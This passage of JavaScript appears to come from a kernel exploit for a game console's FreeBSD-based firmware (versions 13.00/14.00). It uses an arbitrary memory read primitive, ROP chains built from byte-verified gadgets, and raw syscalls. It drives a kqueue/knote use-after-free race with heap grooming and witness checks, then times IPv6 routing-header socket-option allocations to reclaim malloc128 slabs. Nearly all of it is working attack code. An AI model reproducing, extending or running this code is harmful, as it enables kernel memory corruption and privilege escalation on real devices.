fireGateAge = Date.now() - gate.verifiedAtMs;
result.gateMetadata.fireAgeMs = fireGateAge;
if (fireGateAge < 0
|| fireGateAge > HRT_A5_WAIT_GATE_TTL_MS)
throw new Error("c0-attestation-expired-at-fire");
} else {
result.gateMetadata.gateAgeRecheckBypassed = true;
result.gateMetadata.fireAgeMs = null;
}
hrtA5PendingSignalWriteAttempted = true;
result.phaseForceAttempted = true;
riskFired = true;
result.riskFired = true;
result.destructiveWorkAttempted = true;
result.uafAttempted = true;
result.kernelWriteAttempted = true;
criticalStartedAtMs = Date.now();
triggerPrepared(mainKnoteTailCtx);
mainReturned = true;
const tailBad = [];
for (let i = 0; i < KNOTE_TAIL; i++) {
const trc = knoteTailStatus.dv.getInt32(i * 8, true);
if (trc !== 0 && tailBad.length < 16)
tailBad.push({ index: i, rc: trc });
}
const stockNativeRc = knoteTailStatus.dv.getInt32(
KNOTE_TAIL * 8, true);
const stockMarker = (p.read4(
stockCloseMarker.addr) >>> 0) === 1;
const tailGuardOk =
knoteTailChanges.dv.getUint32(
KNOTE_TAIL * 0x20, true) === CANARY0
&& knoteTailChanges.dv.getUint32(
KNOTE_TAIL * 0x20 + 4, true) === CANARY1
&& knoteTailChanges.dv.getUint32(
KNOTE_TAIL * 0x20 + 8, true)
=== ((CANARY0 ^ 0xffffffff) >>> 0)
&& knoteTailChanges.dv.getUint32(
KNOTE_TAIL * 0x20 + 12, true)
=== ((CANARY1 ^ 0xffffffff) >>> 0)
&& knoteTailStatus.dv.getUint32(
(KNOTE_TAIL + 1) * 8, true) === CANARY0
&& knoteTailStatus.dv.getUint32(
(KNOTE_TAIL + 1) * 8 + 4, true) === CANARY1
&& knoteTailStatus.dv.getUint32(
(KNOTE_TAIL + 1) * 8 + 8, true)
=== ((CANARY0 ^ 0xffffffff) >>> 0)
&& knoteTailStatus.dv.getUint32(
(KNOTE_TAIL + 1) * 8 + 12, true)
=== ((CANARY1 ^ 0xffffffff) >>> 0);
const tailExact =
(p.read4(knoteTailEntered.addr) >>> 0) === 1
&& tailBad.length === 0
&& stockMarker && stockNativeRc === 0
&& readI32(knoteTailCmpRc) === 0
&& tailGuardOk;
const nativePreHrtAbortProven =
(p.read4(phasePassed.addr) >>> 0) === 0
&& (p.read4(riskReached.addr) >>> 0) === 0
&& readI32(mainRc) === RC_SENTINEL
&& (p.read4(mainPath.addr) >>> 0) === MAIN_ABORT
&& (p.read4(mainRestoreDone.addr) >>> 0) === 1
&& readI32(mainRestoreRc) === 0
&& readI32(mainRestorePrioRc) === 0
&& readI32(mainRestoreCheckRc) === 0
&& readI32(mainRestorePrioCheckRc) === 0
&& bytesEqual(mainNativeMask, mainSavedMask, 16)
&& bytesEqual(mainNativePrio, mainSavedPrio, 4);
knoteTailState = { count: KNOTE_TAIL,
entryState: "A127/F0 after third refill",
afterTail: "A2/F0",
afterStockClose: "A2/F1",
badAdds: tailBad, stockCloseRc: stockNativeRc,
stockCloseMarker: stockMarker,
compareRc: readI32(knoteTailCmpRc),
guardsIntact: tailGuardOk,
nativePreHrtAbortProven: nativePreHrtAbortProven,
exact: tailExact };
result.knoteTail = knoteTailState;
if (stockMarker && stockNativeRc === 0) {
stockKqClose = { returned: true, rc: 0,
native: true };
stockKq = -1;
}
if (!tailExact) {
if (nativePreHrtAbortProven) {
riskFired = false;
result.riskFired = false;
result.destructiveWorkAttempted = false;
result.uafAttempted = false;
result.kernelWriteAttempted = false;
}
throw new Error("knote-tail-aborted-before-hrt");
}
const phaseBad = [];
for (let i = 0; i < PHASE_CALLS; i++) {
const prc = phaseRc.dv.getInt32(i * 8, true);
if (prc !== 0 && phaseBad.length < 16)
phaseBad.push({ index: i, rc: prc });
}
const phaseCmp = readI32(phaseCmpRc);
const phaseSuccessPath =
(p.read4(phasePassed.addr) >>> 0) === 1;
const riskPathMarker =
(p.read4(riskReached.addr) >>> 0) === 1;
const phaseAbortReturned = !phaseSuccessPath
&& !riskPathMarker
&& (p.read4(mainPath.addr) >>> 0) === MAIN_ABORT
&& (p.read4(mainRestoreDone.addr) >>> 0) === 1
&& nativePreHrtAbortProven;
if (phaseAbortReturned) riskFired = false;
const phaseExact = phaseCmp === 0
&& phaseBad.length === 0 && phaseSuccessPath
&& riskPathMarker;
phaseState = { capacity: PHASE_CAPACITY,
calls: PHASE_CALLS, sets: PHASE_SET_CALLS,
clears: PHASE_CLEAR_CALLS,
compareRc: phaseCmp, bad: phaseBad,
successPath: phaseSuccessPath,
riskPathReached: riskPathMarker,
failClosedAbortReturned: phaseAbortReturned,
finalHolders: "socket[127..254]",
exact: phaseExact };
result.riskFired = riskFired;
result.destructiveWorkAttempted = riskFired;
result.uafAttempted = riskFired;
result.kernelWriteAttempted = riskFired;
if (!phaseExact)
throw new Error("phase-force-aborted-before-hrt");
const nativeMainRestoredNow =
(p.read4(mainRestoreDone.addr) >>> 0) === 1
&& readI32(mainRestoreRc) === 0
&& readI32(mainRestorePrioRc) === 0
&& readI32(mainRestoreCheckRc) === 0
&& readI32(mainRestorePrioCheckRc) === 0
&& bytesEqual(mainNativeMask, mainSavedMask, 16)
&& bytesEqual(mainNativePrio, mainSavedPrio, 4);
const imAff = setAffinity(mainSavedMask);
const imPrio = setPriority(mainSavedPrio);
const imAffRead = getAffinity(mainCheckMask);
const imPrioRead = getPriority(mainCheckPrio);
mainImmediateRestore = { affinity: imAff,
priority: imPrio, affinityRead: imAffRead,
priorityRead: imPrioRead,
nativeReadback: nativeMainRestoredNow,
affinityMatches: imAffRead.rc === 0
&& bytesEqual(mainCheckMask,
mainSavedMask, 16),
priorityMatches: imPrioRead.rc === 0
&& bytesEqual(mainCheckPrio,
mainSavedPrio, 4) };
mainSchedulingRestored = nativeMainRestoredNow
&& imAff.rc === 0 && imPrio.rc === 0
&& mainImmediateRestore.affinityMatches
&& mainImmediateRestore.priorityMatches;
if (!mainSchedulingRestored)
throw new Error("main-immediate-scheduling-restore");
workerResult = await waitTask(workerTask, 1000);
if (!workerResult.done)
workerResult = await waitTask(workerTask, 2200);
workerComplete = workerResult.done
&& workerResult.value === true
&& (p.read4(workerDone.addr) >>> 0) === DONE;
workerSchedulingRestored = workerComplete
&& readI32(workerRestoreRc) === 0
&& readI32(workerRestorePrioRc) === 0
&& readI32(workerRestoreCheckRc) === 0
&& readI32(workerRestorePrioCheckRc) === 0
&& bytesEqual(workerRestoredMask,
workerSavedMask, 16)
&& bytesEqual(workerRestoredPrio,
workerSavedPrio, 4);
const preKill = readQword(workerPreKillTsc);
const postKill = readQword(workerPostKillTsc);
const postPoll = readQword(workerPostPollTsc);
const mainPre = readQword(mainPreTsc);
const criticalRet = readQword(mainCriticalReturnTsc);
const mainRet = readQword(mainReturnTsc);
const strictOrder = u64Cmp(preKill, postKill) <= 0
&& u64Cmp(postKill, postPoll) <= 0
&& u64Cmp(postPoll, mainRet) < 0;
const gateExact = readI32(workerWaitRc) === 1
&& readI32(workerCmpRc) === 0
&& userEventMatches(workerGateOut, 0,
GATE_ID, GATE_UDATA);
result.reclaimAttempted = riskFired
&& readI32(mainRc) !== RC_SENTINEL;
const canaryOk =
changes.dv.getUint32(nchanges * 0x20, true)
=== CANARY0
&& changes.dv.getUint32(nchanges * 0x20 + 4, true)
=== CANARY1
&& changes.dv.getUint32(nchanges * 0x20 + 8, true)
=== ((CANARY0 ^ 0xffffffff) >>> 0)
&& changes.dv.getUint32(nchanges * 0x20 + 12, true)
=== ((CANARY1 ^ 0xffffffff) >>> 0);
transactionExact = mainReturned
&& !!knoteCalibration && knoteCalibration.exact
&& !!knoteTailState && knoteTailState.exact
&& phaseExact
&& readI32(mainRc) === 0
&& (p.read4(mainPath.addr) >>> 0) === MAIN_SUCCESS
&& (p.read4(mainRestoreDone.addr) >>> 0) === 1
&& mainSchedulingRestored
&& workerComplete && workerSchedulingRestored
&& gateExact
&& (p.read4(workerEventOk.addr) >>> 0) === EVENT_OK
&& (p.read4(workerAbort.addr) >>> 0) === 0
&& readI32(workerKillRc) === 0
&& readI32(workerPollRc) === 0
&& strictOrder && canaryOk;
result.ordering = { exactGate: gateExact,
killRc: readI32(workerKillRc),
predelZeroPollRc: readI32(workerPollRc),
preKill: preKill, postKill: postKill,
postPoll: postPoll, mainPre: mainPre,
criticalReturn: criticalRet,
mainReturn: mainRet,
strict: strictOrder, mainRc: readI32(mainRc),
mainPath: p.read4(mainPath.addr) >>> 0,
phaseExact: phaseExact,
changeBufferCanaryIntact: canaryOk };
if (!transactionExact)
throw new Error("post-fire-ordering-ambiguous");
const queryPolls = [];
const seen = { predel: 0, final: 0, user1: 0,
user2: 0, hrt2: 0, unknown: [] };
const firstSeenElapsedMs = { predel: null, final: null,
user1: null, user2: null, hrt2: null,
unknown: null };
const noteFirstSeen = function (kind) {
if (firstSeenElapsedMs[kind] === null)
firstSeenElapsedMs[kind] =
criticalStartedAtMs === null
? null
: Date.now() - criticalStartedAtMs;
};
const queryDeadlineMs = Date.now()
+ A5_WITNESS_OBSERVE_MS;
do {
queryOut.u8.fill(0);
queryResult = invoke(function () {
return sc(SYS.kevent, kq, 0, 0,
queryOut.addr, 8,
zeroTimeout.addr).i32;
});
queryPolls.push({ returned: queryResult.returned,
rc: queryResult.rc, errno: queryResult.errno,
elapsedMs: criticalStartedAtMs === null
? null : Date.now() - criticalStartedAtMs });
if (!queryResult.returned || queryResult.rc < 0
|| queryResult.rc > 8) {
seen.unknown.push({ queryFailure: queryResult });
break;
}
for (let i = 0; i < queryResult.rc; i++) {
const at = i * 0x20;
if (userEventMatches(queryOut, at,
PREDEL_ID, PREDEL_UDATA)) {
seen.predel++; noteFirstSeen("predel");
continue;
}
if (userEventMatches(queryOut, at,
FINAL_ID, FINAL_UDATA)) {
seen.final++; noteFirstSeen("final");
continue;
}
if (userEventMatches(queryOut, at,
USER1_ID, USER1_UDATA)) {
seen.user1++; noteFirstSeen("user1");
continue;
}
if (userEventMatches(queryOut, at,
USER2_ID, USER2_UDATA)
&& eventDataIsOne(queryOut, at)) {
seen.user2++; noteFirstSeen("user2");
continue;
}
if (hrtEventMatches(queryOut, at,
HRT2_ID, HRT2_UDATA)) {
seen.hrt2++; noteFirstSeen("hrt2");
continue;
}
noteFirstSeen("unknown");
seen.unknown.push({
ident: queryOut.dv.getUint32(at, true),
filter: queryOut.dv.getInt16(at + 8, true),
flags: queryOut.dv.getUint16(at + 10, true),
dataLo: queryOut.dv.getUint32(at + 16, true),
dataHi: queryOut.dv.getUint32(at + 20, true),
udataLo: queryOut.dv.getUint32(at + 24, true),
udataHi: queryOut.dv.getUint32(at + 28, true)
});
}
if (seen.unknown.length || seen.user1
|| seen.user2 > 1 || seen.hrt2 > 1
|| (seen.user2 === 1 && seen.hrt2 === 1))
break;
if (Date.now() < queryDeadlineMs)
await new Promise(function (resolve) {
setTimeout(resolve, 1);
});
} while (Date.now() < queryDeadlineMs);
queryElapsedMs = criticalStartedAtMs === null
? null : Date.now() - criticalStartedAtMs;
user1Unexpected = seen.user1 !== 0;
user2Witness = seen.user2 === 1;
hrt2Witness = seen.hrt2 === 1;
witnessExact = user2Witness !== hrt2Witness;
const beforeHrt2Deadline = queryElapsedMs !== null
&& queryElapsedMs >= 0
&& queryElapsedMs
< HRT2_DEADLINE_SECONDS * 1000;
queryExact = queryResult.returned
&& seen.predel === 1 && seen.final === 1
&& !user1Unexpected
&& seen.user2 <= 1 && seen.hrt2 <= 1
&& seen.unknown.length === 0
&& witnessExact && beforeHrt2Deadline;
result.witness = { user2FixedIncrement: user2Witness,
hrt2EarlyActivation: hrt2Witness,
kind: user2Witness ? "old-callback-entered-before-user2-attach"
: (hrt2Witness
? "old-task-observed-reused-hrt2-context"
: null),
user1Unexpected: user1Unexpected,
seen: seen, firstSeenElapsedMs: firstSeenElapsedMs,
observeWindowMs: A5_WITNESS_OBSERVE_MS,
polls: queryPolls,
queryElapsedMs: queryElapsedMs,
hrt2DeadlineSeconds: HRT2_DEADLINE_SECONDS,
beforeLegitimateHrt2Deadline: beforeHrt2Deadline,
exact: queryExact };
if (!queryExact)
throw new Error("uaf-witness-query-ambiguous");
barrier = invoke(function () {
return sc(SYS.kevent, kq, 0, 0, 0, 0, 0).i32;
});
barrierPassed = barrier.returned && barrier.rc === 0;
if (!barrierPassed)
throw new Error("zero-work-kqueue-barrier");
drainRem.u8.fill(0);
signalDrain = invoke(function () {
return sc(SYS.nanosleep, drainReq.addr,
drainRem.addr).i32;
});
signalDrainPassed = signalDrain.returned
&& (signalDrain.rc === 0
|| (signalDrain.rc === -1
&& signalDrain.errno === EINTR));
if (!signalDrainPassed)
throw new Error("signal-drain-before-restore");
} catch (e) {
stage = (e && e.message) ? e.message : String(e);
result.error = stage;
if (!riskFired && workerTask
&& (p.read4(workerDone.addr) >>> 0) !== DONE) {
prefireWorkerRelease = invoke(function () {
return sc(SYS.kevent, kq,
changes.addr.add32(0x20),
1, 0, 0, 0).i32;
});
}
} finally {
let mainJsRestore = null, mainJsRestorePrio = null;
if (mainTouched) {
mainJsRestore = setAffinity(mainSavedMask);
mainJsRestorePrio = setPriority(mainSavedPrio);
const ar = getAffinity(mainCheckMask);
const pr = getPriority(mainCheckPrio);
mainRestoreReadback = { affinity: ar, priority: pr,
affinityMatches: ar.rc === 0
&& bytesEqual(mainCheckMask,
mainSavedMask, 16),
priorityMatches: pr.rc === 0
&& bytesEqual(mainCheckPrio,
mainSavedPrio, 4) };
const nativeRestored = mainReturned
&& (p.read4(mainRestoreDone.addr) >>> 0) === 1
&& readI32(mainRestoreRc) === 0
&& readI32(mainRestorePrioRc) === 0
&& readI32(mainRestoreCheckRc) === 0
&& readI32(mainRestorePrioCheckRc) === 0
&& bytesEqual(mainNativeMask,
mainSavedMask, 16)
&& bytesEqual(mainNativePrio,
mainSavedPrio, 4);
mainSchedulingRestored = mainJsRestore.rc === 0
&& mainJsRestorePrio.rc === 0
&& mainRestoreReadback.affinityMatches
&& mainRestoreReadback.priorityMatches
&& (!riskFired || nativeRestored);
} else {
mainSchedulingRestored = true;
}
if (workerTask && !workerComplete) {
workerResult = await waitTask(workerTask, 2200);
workerComplete = workerResult.done
&& workerResult.value === true
&& (p.read4(workerDone.addr) >>> 0) === DONE;
}
if (workerTask)
workerSchedulingRestored = workerComplete
&& readI32(workerRestoreRc) === 0
&& readI32(workerRestorePrioRc) === 0
&& readI32(workerRestoreCheckRc) === 0
&& readI32(workerRestorePrioCheckRc) === 0
&& bytesEqual(workerRestoredMask,
workerSavedMask, 16)
&& bytesEqual(workerRestoredPrio,
workerSavedPrio, 4);
else
workerSchedulingRestored = true;
if (!riskFired) {
if (!workerTask || workerComplete) {
if (kq >= 0) {
kqClose = invoke(function () {
return sc(SYS.close, kq).i32;
});
if (kqClose.returned && kqClose.rc === 0)
kq = -1;
}
if (groomKq >= 0) {
groomKqClose = invoke(function () {
return sc(SYS.close, groomKq).i32;
});
if (groomKqClose.returned
&& groomKqClose.rc === 0)
groomKq = -1;
}
if (stockKq >= 0) {
stockKqClose = invoke(function () {
return sc(SYS.close, stockKq).i32;
});
if (stockKqClose.returned
&& stockKqClose.rc === 0)
stockKq = -1;
}
socketCleanup = closeBareSockets();
if (installed) {
const hr = invoke(function () {
return sc(SYS.sigaction, SIGWINCH,
oldSa.addr, 0).i32;
});
verifySa.u8.fill(0);
const vr = sc(SYS.sigaction, SIGWINCH,
0, verifySa.addr).i32;
handlerRestored = hr.returned && hr.rc === 0
&& vr === 0
&& bytesEqual(oldSa, verifySa, 0x20);
installed = !handlerRestored;
} else {
handlerRestored = true;
}
const mr = sc(SYS.sigprocmask, 0, 0,
maskAfter.addr).i32;
maskRestored = mr === 0
&& bytesEqual(maskBefore, maskAfter, 0x10);
cleanupVerified = kq < 0 && groomKq < 0
&& stockKq < 0
&& socketCleanup.closed === sockets.length
&& handlerRestored && maskRestored
&& mainSchedulingRestored
&& workerSchedulingRestored;
if (!cleanupVerified) deferAll();
} else {
hrtPinnedPhaseUnknown = true;
deferAll();
}
} else {
deferAll();
}
if (!mainSchedulingRestored
|| !workerSchedulingRestored) {
hrtPinnedPhaseUnknown = true;
result.powerCycleRequired = true;
hrtDeferredState = true;
}
hrtA4TransactionActive = false;
}
const evidencePassed = riskFired && transactionExact
&& queryExact && witnessExact
&& workerComplete && mainSchedulingRestored
&& workerSchedulingRestored
&& barrierPassed && signalDrainPassed;
result.stage = evidencePassed
? "uaf-witness-observed-power-cycle-required"
: (stage || "cleanup-or-fired-state-ambiguous");
result.uafWitnessObserved = evidencePassed;
result.fixedKernelWriteWitnessObserved = evidencePassed
&& user2Witness;
result.claim = evidencePassed
? "UAF attribution witness observed; taskq join is unproven, power cycle required; no arbitrary R/W claim"
: "no kernel-write or arbitrary R/W claim";
result.reclaimAttempted = riskFired
&& readI32(mainRc) !== RC_SENTINEL;
result.allocatorPhase = phaseState;
result.allocatorReclaimDeterministic = false;
result.allocatorReclaimPlanExact = !!phaseState
&& phaseState.exact && !!knoteCalibration
&& knoteCalibration.exact && !!knoteTailState
&& knoteTailState.exact;
result.transactionExact = transactionExact;
result.queryTransportHealthy = !!result.witness
&& result.witness.seen.predel === 1
&& result.witness.seen.final === 1
&& result.witness.seen.unknown.length === 0
&& result.witness.polls.every(function (v) {
return v.returned && v.rc >= 0 && v.rc <= 8;
});
result.main = { returned: mainReturned,
rc: readI32(mainRc), path: p.read4(mainPath.addr) >>> 0,
prewarm: prewarm,
requestedScheduling: mainRequested,
immediateRestore: mainImmediateRestore,
restoredReadback: mainRestoreReadback,
schedulingRestored: mainSchedulingRestored };
result.nativePlanAudit = planAudit;
result.worker = { complete: workerComplete,
waitRc: readI32(workerWaitRc),
compareRc: readI32(workerCmpRc),
killRc: readI32(workerKillRc),
predelPollRc: readI32(workerPollRc),
schedulingRestored: workerSchedulingRestored };
result.directedSignalPostAccepted = riskFired
&& readI32(workerKillRc) === 0;
result.postReturnQuery = queryResult;
result.postReturnQueryExact = queryExact;
result.zeroWorkBarrier = barrier;
result.zeroWorkBarrierPassed = barrierPassed;
result.zeroWorkBarrierRole =
"corroborative ordering only; not a taskq join";
result.signalDrain = signalDrain;
result.signalDrainPassed = signalDrainPassed;
result.taskqJoinProven = false;
result.cleanup = { targetKqueueClose: kqClose,
groomKqueueClose: groomKqClose,
stockKqueueClose: stockKqClose,
stockSetup: stockSetup,
prefireWorkerRelease: prefireWorkerRelease,
socketCleanup: socketCleanup,
handlerRestored: handlerRestored,
signalMaskRestored: maskRestored,
intentionalRiskHold: riskFired,
complete: cleanupVerified };
result.cleanupVerified = cleanupVerified;
result.cleanupDeferred = !cleanupVerified;
result.handlerHeld = installed;
result.powerCycleRequired = riskFired || !cleanupVerified;
result.heldKqs = hrtDeferredKqs.slice(0);
result.heldFds = hrtDeferredFds.slice(0);
result.passed = evidencePassed;
return result;
};
const hrtUmaMalloc128RefillProof = function (count, core) {
const PROOF = "HRT-UMA-MALLOC128-REFILL-SAFE";
const CURRENT_TID = new int64(0xffffffff, 0xffffffff);
const AF6 = 28, DGRAM = 2, IP6 = 41;
const OPT2292 = 25, RTHDR = 51, TCLASS = 61;
const RLEN = 72, CMSG_LEN = 88;
const RC_SENTINEL = 0x7f7f7f7f;
count = count === undefined ? 512 : (count | 0);
core = core === undefined ? 6 : (core | 0);
const result = {
proof: PROOF, firmware: key, passed: false,
stage: null, error: null, count: count, core: core,
destructiveWorkAttempted: false,
kernelMemorySafetyRaceAttempted: false,
kernelWriteAttempted: false, uafAttempted: false,
hrtObjectCreated: false, objectsHeldDuringProbe: true,
cleanupVerified: false, powerCycleRequired: false
};
const reject = function (stage, detail) {
result.stage = stage;
if (detail !== undefined) result.error = detail;
return result;
};
if (!HRT_A5_SUPPORTED_FW)
return reject("fw13.00-or-fw14.00-only");
if (count < 256 || count > 640 || core < 0 || core >= 128)
return reject("arguments");
if (hrtA4TransactionActive || hrtPinnedPhaseActive
|| hrtA5WaitWindowActive)
return reject("timing-transaction-active");
if (hrtPinnedPhaseUnknown || hrtDeferredState
|| hrtDeferredKqs.length || hrtDeferredFds.length)
return reject("unsafe-prior-state");
const needed = [SYS.socket, SYS.setsockopt, SYS.getsockopt,
SYS.close, SYS.cpuset_getaffinity,
SYS.cpuset_setaffinity, SYS.rtprio_thread];
for (let i = 0; i < needed.length; i++)
if (!stubAddr.has(needed[i]))
return reject("syscall-stub", needed[i]);
const errorFn = libkernelBase.add32(off.k__error);
const getErrno = function () {
const ep = callAddr(errorFn);
return p.read4(new int64(ep.lo, ep.hi)) | 0;
};
const invoke = function (fn) {
try {
const rc = fn() | 0;
return { returned: true, rc: rc,
errno: rc === -1 ? getErrno() : 0 };
} catch (e) {
return { returned: false, rc: -999, errno: -999,
error: (e && e.message) ? e.message : String(e) };
}
};
const bytesEqual = function (a, b, n) {
for (let i = 0; i < n; i++)
if (a.u8[i] !== b.u8[i]) return false;
return true;
};
const readI32At = function (a, at) {
return a.dv.getInt32(at, true);
};
const qwordAt = function (a, at) {
return { lo: a.dv.getUint32(at, true) >>> 0,
hi: a.dv.getUint32(at + 4, true) >>> 0 };
};
const delta64 = function (after, before) {
let lo = (after.lo - before.lo) >>> 0;
const borrow = (after.lo >>> 0) < (before.lo >>> 0)
? 1 : 0;
const hi = (after.hi - before.hi - borrow) >>> 0;
if (hi > 0x1fffff) return null;
return hi * 4294967296 + lo;
};
const median = function (values) {
if (!values.length) return null;
const a = values.slice(0).sort(function (x, y) {
return x - y;
});
const m = a.length >> 1;
return a.length & 1 ? a[m] : (a[m - 1] + a[m]) / 2;
};
const percentile = function (values, pctl) {
if (!values.length) return null;
const a = values.slice(0).sort(function (x, y) {
return x - y;
});
return a[Math.min(a.length - 1,
Math.max(0, Math.floor((a.length - 1) * pctl)))];
};
const fds = [], closed = [];
const savedMask = alloc(0x10), savedPrio = alloc(8);
const oneMask = alloc(0x10), workPrio = alloc(8);
const checkMask = alloc(0x10), checkPrio = alloc(8);
const restoredMask = alloc(0x10), restoredPrio = alloc(8);
const finalMask = alloc(0x10), finalPrio = alloc(8);
const enterAff = alloc(8), enterPrio = alloc(8);
const enterAffCheck = alloc(8), enterPrioCheck = alloc(8);
const leaveAff = alloc(8), leavePrio = alloc(8);
const leaveAffCheck = alloc(8), leavePrioCheck = alloc(8);
const rthdr = alloc(RLEN), cmsg = alloc(CMSG_LEN);
const readback = alloc(RLEN), readbackLen = alloc(8);
const tclass = alloc(8), times = alloc(count * 16);
const rcs = alloc(count * 8);
const all = [savedMask, savedPrio, oneMask, workPrio,
checkMask, checkPrio, restoredMask, restoredPrio,
enterAff, enterPrio, enterAffCheck, enterPrioCheck,
leaveAff, leavePrio, leaveAffCheck, leavePrioCheck,
finalMask, finalPrio,
rthdr, cmsg, readback, readbackLen, tclass, times, rcs];
for (let i = 0; i < all.length; i++) all[i].u8.fill(0);
for (let i = 0; i < count; i++)
rcs.dv.setUint32(i * 8, RC_SENTINEL, true);
oneMask.u8[(core / 8) | 0] = 1 << (core & 7);
workPrio.dv.setUint16(0, RTP_PRIO_FIFO, true);
workPrio.dv.setUint16(2, RTP, true);
tclass.dv.setInt32(0, 0, true);
rthdr.dv.setUint8(1, 8);
rthdr.dv.setUint8(3, 4);
for (let o = 8; o + 4 <= RLEN; o += 4)
rthdr.dv.setUint32(o, 0x51525354, true);
cmsg.dv.setUint32(0, CMSG_LEN, true);
cmsg.dv.setInt32(4, IP6, true);
cmsg.dv.setInt32(8, RTHDR, true);
cmsg.dv.setUint32(12, 0, true);
cmsg.u8.set(rthdr.u8, 16);
let nativeReturned = false, schedulingRestored = false;
let schedulingSaved = false, schedulingTouched = false;
let ordinaryRestoreVerified = false;
let precreateOk = 0, cleanupCleared = 0, cleanupClosed = 0;
let warm = null;
try {
let r = invoke(function () {
return sc(SYS.cpuset_getaffinity,
CPU_LEVEL_WHICH, CPU_WHICH_TID, CURRENT_TID,
0x10, savedMask.addr).i32;
});
if (!r.returned || r.rc !== 0)
throw new Error("save-affinity");
r = invoke(function () {
return sc(SYS.rtprio_thread, RTP_LOOKUP,
0, savedPrio.addr).i32;
});
if (!r.returned || r.rc !== 0)
throw new Error("save-priority");
schedulingSaved = true;
if (!(savedMask.u8[(core / 8) | 0]
& (1 << (core & 7))))
throw new Error("core-not-allowed");
for (let i = 0; i < count; i++) {
const fd = sc(SYS.socket, AF6, DGRAM, 0).i32;
if (fd < 0) throw new Error("socket-" + i);
fds.push(fd); closed.push(false);
}
for (let i = 0; i < fds.length; i++) {
const sr = sc(SYS.setsockopt, fds[i], IP6, TCLASS,
tclass.addr, 4).i32;
if (sr !== 0) throw new Error("tclass-" + i);
precreateOk++;
}
const ws = invoke(function () {
return sc(SYS.setsockopt, fds[0], IP6, OPT2292,
cmsg.addr, CMSG_LEN).i32;
});
readbackLen.dv.setUint32(0, RLEN, true);
const wg = invoke(function () {
return sc(SYS.getsockopt, fds[0], IP6, RTHDR,
readback.addr, readbackLen.addr).i32;
});
const wc = invoke(function () {
return sc(SYS.setsockopt, fds[0], IP6, RTHDR,
0, 0).i32;
});
warm = { set: ws, get: wg, clear: wc,
exact: ws.rc === 0 && wg.rc === 0 && wc.rc === 0
&& readbackLen.dv.getUint32(0, true) === RLEN
&& bytesEqual(readback, rthdr, RLEN) };
if (!warm.exact) throw new Error("option25-warm-gate");
const ctx = makeCtx("hrt-uma128-refill-safe", 0x40000);
if (!ctx) throw new Error("context");
const T = { cpuid: g(0x4af150),
rdtsc: libkernelBase.add32(HRT_A5_TIMING_RVAS.rdtsc),
ret: g(off.wk_POP_RAX_RET).add32(1) };
const bytesAt = function (addr, expected) {
try {
for (let i = 0; i < expected.length; i++)
if ((p.read1(addr.add32(i)) & 0xff)
!== expected[i])
return false;
return true;
} catch (_) { return false; }
};
const cpuidBytes = [0x53,0x89,0xf1,0x89,0xf8,0x0f,
0xa2,0x89,0xc9,0x48,0xc1,0xe2,0x20,0x48,0xc1,
0xe3,0x20,0x89,0xc0,0x48,0x09,0xca,0x48,0x09,
0xd8,0x5b,0xc3];
const rdtscBytes = [0x0f,0x31,0x89,0xc0,0x48,0xc1,
0xe2,0x20,0x48,0x09,0xd0,0xc3];
if (!bytesAt(T.cpuid, cpuidBytes)
|| !bytesAt(T.rdtsc, rdtscBytes)
|| (p.read1(T.ret) & 0xff) !== 0xc3)
throw new Error("native-byte-gate");
const appendTsc = function (b, dst) {
return b.args([0, 0]).call(T.cpuid)
.rawRepeat(T.ret, 1).call(T.rdtsc)
.saveRax(dst);
};
const enterRc = { setAffinity: enterAff,
setPriority: enterPrio,
checkAffinity: enterAffCheck,
checkPriority: enterPrioCheck };
const leaveRc = { restoreAffinity: leaveAff,
restorePriority: leavePrio,
checkAffinity: leaveAffCheck,
checkPriority: leavePrioCheck };
let b = appendHrtNativeScheduleEnter(chain(ctx),
CURRENT_TID, oneMask, workPrio, enterRc,
checkMask, checkPrio);
for (let i = 0; i < count; i++) {
b = appendTsc(b, times.addr.add32(i * 16))
.args([fds[i], IP6, OPT2292,
cmsg.addr, CMSG_LEN])
.call(stubAddr.get(SYS.setsockopt))
.saveRax(rcs.addr.add32(i * 8));
b = appendTsc(b, times.addr.add32(i * 16 + 8));
}
b = appendHrtNativeScheduleLeave(b, CURRENT_TID,
savedMask, savedPrio, leaveRc,
restoredMask, restoredPrio).end();
schedulingTouched = true;
fireCtx(ctx, b.insts, b.targetIdx);
nativeReturned = true;
schedulingRestored = readI32At(enterAff, 0) === 0
&& readI32At(enterPrio, 0) === 0
&& readI32At(enterAffCheck, 0) === 0
&& readI32At(enterPrioCheck, 0) === 0
&& readI32At(leaveAff, 0) === 0
&& readI32At(leavePrio, 0) === 0
&& readI32At(leaveAffCheck, 0) === 0
&& readI32At(leavePrioCheck, 0) === 0
&& bytesEqual(checkMask, oneMask, 0x10)
&& bytesEqual(checkPrio, workPrio, 4)
&& bytesEqual(restoredMask, savedMask, 0x10)
&& bytesEqual(restoredPrio, savedPrio, 4);
if (!schedulingRestored)
throw new Error("native-scheduling");
const deltas = [], badRc = [], unordered = [];
for (let i = 0; i < count; i++) {
const before = qwordAt(times, i * 16);
const after = qwordAt(times, i * 16 + 8);
const d = delta64(after, before);
if (d === null) unordered.push(i);
deltas.push(d);
const rc = readI32At(rcs, i * 8);
if (rc !== 0) badRc.push({ index: i, rc: rc });
}
const finite = deltas.filter(function (v) {
return Number.isFinite(v);
});
const ranked = deltas.map(function (v, i) {
return { index: i, cycles: v };
}).filter(function (x) {
return Number.isFinite(x.cycles);
}).sort(function (a, b) {
return b.cycles - a.cycles;
}).slice(0, 48);
const byIndex = ranked.slice(0).sort(function (a, b) {
return a.index - b.index;
});
const gaps = [];
for (let i = 1; i < byIndex.length; i++)
gaps.push(byIndex[i].index - byIndex[i - 1].index);
result.nativeReturned = nativeReturned;
result.schedulingRestored = schedulingRestored;
result.precreateOk = precreateOk;
result.warm = warm;
result.callsOk = count - badRc.length;
result.badRc = badRc.slice(0, 8);
result.unordered = unordered.slice(0, 8);
result.timingCycles = { median: median(finite),
p90: percentile(finite, 0.90),
p99: percentile(finite, 0.99),
max: finite.length ? Math.max.apply(null, finite) : null,
top: ranked, adjacentTopGaps: gaps,
all: deltas,
last256: deltas.slice(Math.max(0,
deltas.length - 256)) };
result.passed = nativeReturned && schedulingRestored
&& precreateOk === count && warm.exact
&& badRc.length === 0 && unordered.length === 0;
result.stage = result.passed
? "held-allocation-timing-captured"
: "probe-invariant";
} catch (e) {
result.stage = result.stage || "exception";
result.error = (e && e.message) ? e.message : String(e);
} finally {
if (schedulingSaved) {
try {
const ra = sc(SYS.cpuset_setaffinity,
CPU_LEVEL_WHICH, CPU_WHICH_TID, CURRENT_TID,
0x10, savedMask.addr).i32;
const rp = sc(SYS.rtprio_thread, RTP_SET, 0,
savedPrio.addr).i32;
